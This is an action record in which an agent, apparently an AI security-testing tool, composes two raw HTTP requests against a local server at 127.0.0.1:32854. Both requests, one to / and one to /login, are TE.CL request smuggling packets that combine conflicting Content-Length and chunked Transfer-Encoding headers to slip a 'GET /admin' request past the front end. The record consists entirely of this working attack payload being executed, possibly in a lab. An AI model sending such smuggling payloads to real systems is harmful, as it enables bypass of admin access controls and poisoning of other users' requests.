# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"te_cl_smuggling_test","next_movements":[],"server_name":"","tool_compose_payload":"[{\"call_id\":\"te_cl_root\",\"tool_name\":\"send_http_request_packet\",\"call_intent\":\"对/端点发送TE.CL走私包(Transfer-Encoding:chunked前端解析+Content-Length:3后端截断，前缀GET /admin污染后续请求)观察错位\",\"depends_on\":[],\"params\":{\"packet\":\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 3\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\n\\r\\n\",\"https\":\"no\",\"redirect-times\":0,\"timeout-seconds\":10,\"regexp-match\":\"^(HTTP/|Server|Date|Content-|Connection|Transfer|admin)\",\"context-line\":20}},{\"call_id\":\"te_cl_login\",\"tool_name\":\"send_http_request_packet\",\"call_intent\":\"对/login端点发送TE.CL走私包观察错位\",\"depends_on\":[],\"params\":{\"packet\":\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 3\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\n\\r\\n\",\"https\":\"no\",\"redirect-times\":0,\"timeout-seconds\":10,\"regexp-match\":\"^(HTTP/|Server|Date|Content-|Connection|Transfer|admin)\",\"context-line\":20}}]"}
```

